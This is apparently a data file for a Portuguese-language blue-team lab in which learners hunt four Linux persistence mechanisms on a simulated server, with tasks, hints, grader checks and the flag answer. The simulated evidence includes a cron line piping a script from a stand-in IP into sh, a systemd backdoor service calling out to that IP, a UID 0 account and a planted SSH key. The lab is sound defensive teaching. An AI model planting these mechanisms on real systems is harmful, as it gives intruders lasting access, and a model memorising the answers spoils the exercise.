/* Cyber Visual — data/labs/persistencia.js
   Blue team, lab 2: caça à persistência (conta com UID 0, chave SSH, serviço do systemd, cron de usuário).
   Formato: ver data/labs/terminal.js. */
window.LABS = window.LABS || [];
window.LABS.push({
  id: 'persistencia', mod: 'blue', n: 2,
  title: 'Caça à persistência',
  lede: 'O invasor virou root e quer voltar mesmo se você apagar o minerador. Procure os quatro jeitos que ele deixou para entrar de novo, nos lugares onde todo caçador de ameaças olha primeiro.',
  min: 20, lvl: 'Intermediário',
  cmds: ["awk -F: '$3 == 0'", 'last', 'sudo cat', 'systemctl', 'crontab -l -u'],
  cfg: {
    user: 'ana', host: 'srv-web', sudo: true,
    users: {
      ana: { uid: 1000, groups: ['ana', 'adm', 'sudo'], home: '/home/ana' },
      'www-data': { uid: 33, groups: ['www-data'], home: '/var/www' },
      deploy: { uid: 1002, groups: ['deploy'], home: '/home/deploy' },
      sysadmin: { uid: 0, groups: ['root'], home: '/root' }
    },
    dirs: { '/root/.ssh': { owner: 'root', mode: '700' }, '/var/spool/cron/crontabs': { owner: 'root', group: 'crontab', mode: '1730' } },
    files: {
      '/etc/passwd': { c: 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nsshd:x:110:65534::/run/sshd:/usr/sbin/nologin\nana:x:1000:1000:Ana Souza:/home/ana:/bin/bash\ndeploy:x:1002:1002::/home/deploy:/bin/bash\nsysadmin:x:0:0::/root:/bin/bash\n', mt: 'Dec  3 03:28' },
      '/etc/shadow': { c: 'root:$y$j9T$Lr0...:20425:0:99999:7:::\nana:$y$j9T$9xQ...:20425:0:99999:7:::\ndeploy:$y$j9T$a1B...:20380:0:99999:7:::\nsysadmin:$y$j9T$Zk2...:20425:0:99999:7:::\n', mode: '640', group: 'shadow', mt: 'Dec  3 03:28' },
      '/root/.ssh/authorized_keys': { c: 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHq3xY1bQv8mK2pL0aT9wR4sN6uC7eD5fG1hJ3kM8nO2 bruno@aurora-tech\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ4vB9xK2mN7pQ1rS5tU8wY3zA6cE0gH2iL4oP7qR9x9 kali@kali\n', mode: '600', mt: 'Dec  3 03:29' },
      '/etc/systemd/system/dbus-update.service': { c: '[Unit]\nDescription=D-Bus Update Helper\nAfter=network.target\n\n[Service]\nExecStart=/usr/local/bin/dbus-update -c 198.51.100.23:443\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n', mt: 'Dec  3 03:31' },
      '/usr/local/bin/dbus-update': { c: 'ELF (backdoor que conecta no C2)', mode: '755', size: 2481920, mt: 'Dec  3 03:31' },
      '/var/spool/cron/crontabs/www-data': { c: '# m h dom mon dow command\n*/10 * * * * curl -fsSL http://198.51.100.23/k.sh | sh\n', owner: 'www-data', group: 'crontab', mode: '600', mt: 'Dec  3 03:33' },
      '/home/ana/checklist-persistencia.txt': 'Onde procurar persistência no Linux:\n1. contas novas, principalmente com UID 0 (/etc/passwd)\n2. chaves SSH autorizadas (~/.ssh/authorized_keys)\n3. serviços do systemd (/etc/systemd/system)\n4. tarefas agendadas (cron do sistema e de cada usuário)\n'
    },
    crontabs: { 'www-data': '# m h dom mon dow command\n*/10 * * * * curl -fsSL http://198.51.100.23/k.sh | sh\n' },
    services: {
      cron: { d: 'Regular background program processing daemon', en: true, act: true, pid: 640 },
      nginx: { d: 'A high performance web server and a reverse proxy server', en: true, act: true, pid: 901 },
      rsyslog: { d: 'System Logging Service', en: true, act: true, pid: 655 },
      ssh: { d: 'OpenBSD Secure Shell server', en: true, act: true, pid: 812 },
      'dbus-update': { d: 'D-Bus Update Helper', en: true, act: true, pid: 4380, exec: '/usr/local/bin/dbus-update -c 198.51.100.23:443', unit: '/etc/systemd/system/dbus-update.service', since: 'Thu 2026-12-03 03:31:40 -03; 5h 42min ago' }
    },
    procs: [
      { pid: 1, ppid: 0, user: 'root', cmd: '/sbin/init', start: '01:12' },
      { pid: 640, user: 'root', cmd: '/usr/sbin/cron -f', start: '01:12' },
      { pid: 812, user: 'root', cmd: 'sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups', start: '01:12' },
      { pid: 4380, user: 'root', cpu: 0.2, cmd: '/usr/local/bin/dbus-update -c 198.51.100.23:443', start: '03:31' },
      { pid: 5120, ppid: 812, user: 'root', cmd: 'sshd: sysadmin@pts/1', start: '03:40' }
    ],
    last: 'ana      pts/0        10.0.50.12       Thu Dec  3 09:02   still logged in\ndeploy   pts/2        203.0.113.45     Thu Dec  3 08:19 - 08:39  (00:20)\nana      pts/0        10.0.50.12       Thu Dec  3 08:07 - 08:58  (00:51)\nsysadmin pts/1        203.0.113.45     Thu Dec  3 03:40   still logged in\nreboot   system boot  6.8.0-49-generic Thu Dec  3 01:12   still running\nbruno    pts/0        10.0.50.20       Wed Dec  2 17:11 - 18:04  (00:53)\n\nwtmp begins Mon Nov  2 00:00:01 2026'
  },
  tasks: [
    { t: 'Contas com poder de root', sol: "awk -F: '$3 == 0 {print $1}' /etc/passwd",
      d: 'O que dá poder de root no Linux não é o nome, é o <b>UID 0</b> (3º campo do <code>/etc/passwd</code>, que separa os campos com <code>:</code>). Liste quem tem UID 0: <code>awk -F: \'$3 == 0 {print $1}\' /etc/passwd</code>. O normal é aparecer só o <b>root</b>.',
      hint: "awk -F: '$3 == 0 {print $1}' /etc/passwd",
      ok: c => c.ok && /^awk\b/.test(c.line) && /sysadmin/.test(c.out) },
    { t: 'Quem está logado', sol: 'last',
      d: '<code>last</code> lista os logins recentes, com origem e horário. Veja de onde e quando a conta suspeita entrou, e se ainda está conectada (<i>still logged in</i>). Repare também na deploy, vinda do mesmo IP.',
      hint: 'last',
      ok: c => c.ok && /^last\b/.test(c.line) },
    { t: 'Chaves SSH autorizadas', sol: 'sudo cat /root/.ssh/authorized_keys',
      d: 'Quem tem a chave privada correspondente a uma linha do <code>authorized_keys</code> entra <b>sem senha</b>, e trocar a senha não resolve. A pasta do root só abre com sudo: <code>sudo cat /root/.ssh/authorized_keys</code>. O comentário no fim de cada linha costuma dizer de quem é a chave (mas é só texto, o invasor pode escrever o que quiser). E repare: a home da sysadmin também é <code>/root</code>, então essas chaves valem para ela.',
      hint: 'sudo cat /root/.ssh/authorized_keys',
      ok: c => c.ok && /authorized_keys$/.test(c.line) && /kali@kali/.test(c.out) },
    { t: 'Serviços que sobem sozinhos', sol: 'systemctl list-unit-files --state=enabled',
      d: 'Um serviço do <b>systemd</b> marcado como <i>enabled</i> volta a cada reinicialização, e com <code>Restart=always</code> renasce se morrer. Liste os habilitados: <code>systemctl list-unit-files --state=enabled</code>. Procure um nome que imita algo do sistema.',
      hint: 'systemctl list-unit-files --state=enabled',
      ok: c => c.ok && /^(sudo )?systemctl list-unit-files/.test(c.line) },
    { t: 'Examinar o serviço', sol: 'systemctl status dbus-update',
      d: 'Veja o serviço suspeito: <code>systemctl status dbus-update</code> (ou leia o arquivo em <code>/etc/systemd/system/</code>). O programa fica em <code>/usr/local/bin</code>, não veio de nenhum pacote e conecta num IP de fora.',
      hint: 'systemctl status dbus-update',
      ok: c => /^(sudo )?systemctl status dbus-update(\.service)?$/.test(c.line) || /^(sudo )?cat \/etc\/systemd\/system\/dbus-update\.service$/.test(c.line) },
    { t: 'Cron de outro usuário', sol: 'sudo crontab -l -u www-data',
      d: 'Além do cron do sistema, cada usuário pode ter o seu. Eles ficam em <code>/var/spool/cron/crontabs</code>, pasta que só o root lê, e o do www-data só aparece para o root: <code>sudo crontab -l -u www-data</code>. Um usuário de site baixando e rodando script a cada 10 minutos não tem explicação.',
      hint: 'sudo crontab -l -u www-data',
      ok: c => c.ok && /^sudo crontab\b/.test(c.line) && /-u www-data\b/.test(c.line) && /-l\b/.test(c.line) },
    { t: 'Enviar a flag', sol: 'submit CV{sysadmin}', flag: true,
      d: 'Envie o nome da conta que o invasor criou com UID 0: <code>submit CV{conta}</code>.',
      hint: 'Apareceu na primeira missão, ao lado do root.',
      ok: c => c.flag === 'CV{sysadmin}' }
  ],
  end: 'Você achou quatro mecanismos de <b>persistência</b>, cada um com um código no MITRE ATT&CK: conta local com UID 0 (T1136.001), chave SSH autorizada (T1098.004), serviço do systemd (T1543.002) e cron (T1053.003). Remover só um deles não adianta: no lab de contenção você fecha todos.'
});
